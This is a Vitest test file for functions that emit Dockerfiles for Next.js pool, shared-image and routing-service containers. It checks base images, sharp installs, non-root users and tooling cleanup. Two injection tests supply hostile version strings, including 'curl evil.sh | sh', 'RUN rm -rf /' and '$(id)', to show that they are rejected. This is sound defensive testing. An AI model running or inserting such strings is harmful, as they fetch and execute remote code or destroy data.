// tests/emit/dockerfiles.test.ts
import { describe, it, expect } from "vitest";
import {
  generateDockerfile,
  generateLayeredPoolDockerfile,
  generatePoolBaseDockerfile,
  generatePoolDockerfile,
  generateRoutingServiceDockerfile,
  DEFAULT_EMITTED_NODE_VERSION,
  GO_BUILDER_DIGEST_ENV,
} from "../../src/emit/dockerfiles.js";

describe("emitted base image", () => {
  it("builds the cache from each image layout and inherits it in pool deltas", () => {
    const options = { buildId: "abc123", middleCache: true };
    expect(generateDockerfile({ ...options, containerStrategy: "shared-image" })).toContain(
      "COPY ./config/middle-cache.go ./main.go",
    );
    expect(generatePoolDockerfile({ ...options, poolName: "ssr" })).toContain(
      "COPY context/config/middle-cache.go ./main.go",
    );
    expect(generatePoolBaseDockerfile(options)).toContain(
      "COPY content/config/middle-cache.go ./main.go",
    );
    expect(generateLayeredPoolDockerfile({ buildId: "abc123", poolName: "ssr" })).not.toContain(
      "golang:",
    );
    expect(generatePoolDockerfile({ buildId: "abc123", poolName: "ssr" })).not.toContain(
      "middle-cache",
    );
  });
  it("supports optional ADAPTER_K8S_GO_BUILDER_DIGEST and rejects malformed digests", () => {
    const prev = process.env[GO_BUILDER_DIGEST_ENV];
    try {
      const digest = `sha256:${"a".repeat(64)}`;
      process.env[GO_BUILDER_DIGEST_ENV] = digest;
      expect(
        generatePoolDockerfile({ buildId: "abc123", poolName: "ssr", middleCache: true }),
      ).toContain(`FROM golang:1.26-bookworm@${digest} AS middle-cache-build`);

      process.env[GO_BUILDER_DIGEST_ENV] = "latest";
      expect(() =>
        generatePoolDockerfile({ buildId: "abc123", poolName: "ssr", middleCache: true }),
      ).toThrow(/Invalid ADAPTER_K8S_GO_BUILDER_DIGEST/);
    } finally {
      if (prev === undefined) delete process.env[GO_BUILDER_DIGEST_ENV];
      else process.env[GO_BUILDER_DIGEST_ENV] = prev;
    }
  });

  it("pins the default emitted base image to node:24", () => {
    expect(DEFAULT_EMITTED_NODE_VERSION).toBe("24");
  });

  it("every emitted Dockerfile defaults to a node:24 base image", () => {
    const dockerfiles = [
      generateDockerfile({ containerStrategy: "shared-image", buildId: "abc123" }),
      generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" }),
      generateRoutingServiceDockerfile({ buildId: "abc123" }),
    ];
    for (const dockerfile of dockerfiles) {
      expect(dockerfile).toMatch(/^FROM node:24-slim$/m);
      expect(dockerfile).not.toContain("node:22");
    }
  });
});

describe("generateDockerfile", () => {
  it("generates a valid Dockerfile for shared-image strategy", () => {
    const result = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
    });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("WORKDIR /app");
    expect(result).toContain("COPY --chown=node:node . .");
    expect(result).toContain("NEXT_BUILD_ID=abc123");
    expect(result).toContain('CMD ["node", "pool-server.cjs"]');
  });

  // N50 (review #30): the shared-image strategy copies the app's whole node_modules, which
  // holds the BUILD HOST's @img/* platform packages — not linux-x64 — so it needs the same
  // in-image sharp install escape hatch the pool Dockerfile has. Without it, /_next/image
  // 503s ("sharp is unavailable") from a shared image built on a non-linux-x64 host.
  it("emits a pinned cached multi-stage sharp install owned by node:node when installSharpVersion is set", () => {
    const result = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
      installSharpVersion: "0.34.5",
    });
    expect(result).toContain("FROM node:24-slim AS sharp-install");
    expect(result).toContain(
      "RUN npm install --prefix /tmp/adapter-k8s-sharp --no-save --no-audit --no-fund",
    );
    expect(result).toContain("--os=linux --cpu=x64 --libc=glibc sharp@0.34.5");
    expect(result).toContain(
      "COPY --from=sharp-install --chown=node:node /tmp/adapter-k8s-sharp/node_modules/ /app/node_modules/",
    );
    expect(result).not.toContain("RUN npm install --no-save");
    expect(result.indexOf("COPY --chown=node:node . .")).toBeLessThan(
      result.indexOf("COPY --from=sharp-install"),
    );
    expect(result.indexOf("COPY --from=sharp-install")).toBeLessThan(result.indexOf("USER node"));
  });

  it("rejects an unsafe sharp version (Dockerfile RUN injection)", () => {
    expect(() =>
      generateDockerfile({
        containerStrategy: "shared-image",
        buildId: "abc123",
        installSharpVersion: "0.34.5 && curl evil.sh | sh",
      }),
    ).toThrow(/Unsafe sharp version/);
  });

  it("runs as the non-root node user with node-owned app files", () => {
    const result = generateDockerfile({
      containerStrategy: "shared-image",
      buildId: "abc123",
    });
    expect(result).toContain("USER node");
    // USER must come after COPY (which chowns to node) and before CMD.
    expect(result.indexOf("USER node")).toBeGreaterThan(result.indexOf("COPY --chown=node:node"));
    expect(result.indexOf("USER node")).toBeLessThan(result.indexOf("CMD"));
  });
});

describe("generatePoolDockerfile", () => {
  it("generates a traced-assets Dockerfile with COPY context/ .", () => {
    const result = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
    });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("WORKDIR /app");
    expect(result).toContain("COPY --chown=node:node context/ .");
    expect(result).toContain("POOL_NAME=ssr");
    expect(result).toContain("NEXT_BUILD_ID=abc123");
    expect(result).toContain("USER node");
    expect(result).toContain('CMD ["node", "pool-server.cjs"]');
  });

  // REGRESSION (live build XchOtaGFu6GdF…): pool-server.cjs inlines sharp's JS but
  // requires the native binding at runtime (@img/sharp-linux-x64) — the traced-assets
  // image shipped no @img/* packages and every /_next/image 503'd. When the build host
  // cannot stage the linux-x64 pair, the Dockerfile must install sharp in-image.
  it("emits a pinned cached multi-stage sharp install owned by node:node when installSharpVersion is set", () => {
    const result = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
      installSharpVersion: "0.34.5",
    });
    expect(result).toContain("FROM node:24-slim AS sharp-install");
    expect(result).toContain(
      "RUN npm install --prefix /tmp/adapter-k8s-sharp --no-save --no-audit --no-fund",
    );
    expect(result).toContain("--os=linux --cpu=x64 --libc=glibc sharp@0.34.5");
    expect(result).toContain(
      "COPY --from=sharp-install --chown=node:node /tmp/adapter-k8s-sharp/node_modules/ /app/node_modules/",
    );
    expect(result).not.toContain("RUN npm install --no-save");
    // Must overlay after context/ is copied and before dropping to USER node, with node:node ownership.
    expect(result.indexOf("COPY --chown=node:node context/ .")).toBeLessThan(
      result.indexOf("COPY --from=sharp-install"),
    );
    expect(result.indexOf("COPY --from=sharp-install")).toBeLessThan(result.indexOf("USER node"));
  });

  it("installs the arm64 binding when the arm64 pair could not be staged", () => {
    const result = generatePoolDockerfile({
      poolName: "ssr",
      buildId: "abc123",
      targetPlatform: "linux/arm64",
      installSharpVersion: "0.35.3",
    });
    expect(result).toContain("Build host had no linux/arm64 sharp binding");
    expect(result).toContain("--os=linux --cpu=arm64 --libc=glibc sharp@0.35.3");
    expect(result).not.toContain("--cpu=x64");
  });

  it("emits no npm install by default (packages staged into the context instead)", () => {
    const result = generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" });
    expect(result).not.toContain("npm install");
  });

  // Validate-at-the-point-of-consumption: the version string lands inside a RUN
  // instruction — a tampered sharp package.json must not inject shell.
  it("rejects a sharp version that is not a plain npm version string", () => {
    for (const bad of ["0.34.5 && curl evil.sh|sh", "0.34.5\nRUN rm -rf /", "$(id)", ""]) {
      expect(() =>
        generatePoolDockerfile({ poolName: "ssr", buildId: "abc123", installSharpVersion: bad }),
      ).toThrow(/Unsafe sharp version/);
    }
  });
});

describe("shared pool image layers", () => {
  it("installs dependencies once in a reusable base before copying build content", () => {
    const result = generatePoolBaseDockerfile({
      buildId: "abc123",
      installSharpVersion: "0.34.5",
    });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("COPY --chown=node:node dependencies/ .");
    expect(result).toContain("COPY --chown=node:node content/ .");
    expect(result).toContain("COPY --chown=node:node fetch-cache/ .");
    expect(result.indexOf("dependencies/ .")).toBeLessThan(
      result.indexOf("COPY --from=sharp-install"),
    );
    expect(result.indexOf("COPY --from=sharp-install")).toBeLessThan(result.indexOf("content/ ."));
    expect(result.indexOf("content/ .")).toBeLessThan(result.indexOf("fetch-cache/ ."));
    expect(result).not.toContain("POOL_NAME");
    expect(result).toContain('CMD ["node", "pool-server.cjs"]');
  });

  it("emits a thin pool image whose parent is supplied by the deploy step", () => {
    const result = generateLayeredPoolDockerfile({ poolName: "api", buildId: "abc123" });
    expect(result).toContain(
      "ARG POOL_BASE_IMAGE=localhost/adapter-k8s-pool-base-required--update-cli:latest\n" +
        "FROM ${POOL_BASE_IMAGE}\n",
    );
    expect(result).toContain("COPY --chown=node:node context/ .");
    expect(result).toContain("ENV POOL_NAME=api");
    expect(result).not.toContain("node:24-slim");
    expect(result).not.toContain("npm install");
  });
});

describe("generateRoutingServiceDockerfile", () => {
  it("generates a Dockerfile for the routing service", () => {
    const result = generateRoutingServiceDockerfile({ buildId: "abc123" });
    expect(result).toContain("FROM node:24-slim");
    expect(result).toContain("routing-service.cjs");
    expect(result).toContain("EXPOSE 8443");
    expect(result).toContain("ENV NEXT_BUILD_ID=abc123");
    expect(result).toContain("COPY --chown=node:node context/ .");
    expect(result).toContain("USER node");
    expect(result).not.toContain("POOL_NAME");
    expect(result.indexOf("apt-get install")).toBeLessThan(
      result.indexOf("COPY --chown=node:node context/ ."),
    );
  });

  it("does not bake a TLS cert into the image — the runtime generates one under /tmp/tls", () => {
    const result = generateRoutingServiceDockerfile({ buildId: "abc123" });
    // The per-replica cert is generated at container start (another workstream owns that
    // runtime code); nothing cert-shaped may be baked into an image layer.
    expect(result).not.toContain("openssl req");
    expect(result).not.toContain("tls-cert.pem -out");
    // openssl stays installed for the runtime generation.
    expect(result).toContain("apt-get install -y --no-install-recommends openssl");
    // Cert paths are runtime Deployment configuration, not image metadata. Keeping the
    // private-key path out of ENV also avoids BuildKit's secret-in-ENV warning.
    expect(result).not.toContain("TLS_CERT_FILE");
    expect(result).not.toContain("TLS_KEY_FILE");
  });
});

// Survey batch 2 audits (plans/lessons-from-sibling-adapters.md Tier 5 #26/#28):
// (a) NEXT_ADAPTER_PATH is a BUILD-machine env that activates adapter hooks; carried into the
//     runtime image it changes Next's request-handling branches (adapter-bun deletes it at boot
//     for exactly this reason). The emitted Dockerfiles must never bake it in.
// (b) Four of five official deploy-* templates ship images with no public/ at all (the runner
//     stage never copies it). Ours copies the whole staged context, which includes public/ —
//     pin that the context COPY survives refactors.
describe("emitted Dockerfile hygiene (survey batch 2)", () => {
  const dockerfiles = () => [
    generateDockerfile({ containerStrategy: "shared-image", buildId: "abc123" }),
    generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" }),
    generateRoutingServiceDockerfile({ buildId: "abc123" }),
  ];

  it("never bakes NEXT_ADAPTER_PATH into a runtime image", () => {
    for (const dockerfile of dockerfiles()) {
      expect(dockerfile).not.toContain("NEXT_ADAPTER_PATH");
    }
  });

  it("copies the staged build context (which carries public/) into app images", () => {
    expect(generateDockerfile({ containerStrategy: "shared-image", buildId: "abc123" })).toMatch(
      /^COPY --chown=node:node \. \.$/m,
    );
    expect(generatePoolDockerfile({ poolName: "ssr", buildId: "abc123" })).toMatch(
      /^COPY --chown=node:node context\/ \.$/m,
    );
  });
});

describe("runtime package-manager cleanup", () => {
  const options = { buildId: "tooling-cleanup", installSharpVersion: "0.34.5" };
  it.each([
    ["shared image", () => generateDockerfile({ ...options, containerStrategy: "shared-image" })],
    ["pool image", () => generatePoolDockerfile({ ...options, poolName: "ssr" })],
    ["pool parent", () => generatePoolBaseDockerfile(options)],
  ])("keeps npm available for sharp, then removes it from the %s", (_name, generate) => {
    const dockerfile = generate();
    const cleanup = dockerfile.indexOf("RUN rm -rf /usr/local/lib/node_modules/npm");
    expect(dockerfile).toContain("npm cache clean --force");
    expect(cleanup).toBeGreaterThan(dockerfile.lastIndexOf("FROM node:"));
    expect(cleanup).toBeGreaterThan(dockerfile.indexOf("npm cache clean --force"));
    expect(cleanup).toBeLessThan(dockerfile.indexOf("USER node"));
    expect(dockerfile.slice(cleanup)).not.toContain("npm install");
    for (const path of [
      "/usr/local/lib/node_modules/corepack",
      "/usr/local/bin/npm",
      "/usr/local/bin/npx",
      "/usr/local/bin/corepack",
    ]) {
      expect(dockerfile.slice(cleanup)).toContain(path);
    }
    expect(dockerfile).toContain('CMD ["node", "pool-server.cjs"]');
  });

  it("removes package-manager tooling from the routing image while retaining openssl", () => {
    const dockerfile = generateRoutingServiceDockerfile({ buildId: "tooling-cleanup" });
    expect(dockerfile).toContain("apt-get install -y --no-install-recommends openssl");
    const cleanup = dockerfile.indexOf("RUN rm -rf /usr/local/lib/node_modules/npm");
    expect(cleanup).toBeGreaterThan(dockerfile.indexOf("apt-get install"));
    expect(cleanup).toBeLessThan(dockerfile.indexOf("USER node"));
    expect(dockerfile.slice(cleanup)).toContain("/usr/local/lib/node_modules/corepack");
    expect(dockerfile.slice(cleanup)).toContain(
      "/usr/local/bin/npm /usr/local/bin/npx /usr/local/bin/corepack",
    );
    expect(dockerfile).toContain('CMD ["node", "routing-service.cjs"]');
  });
});
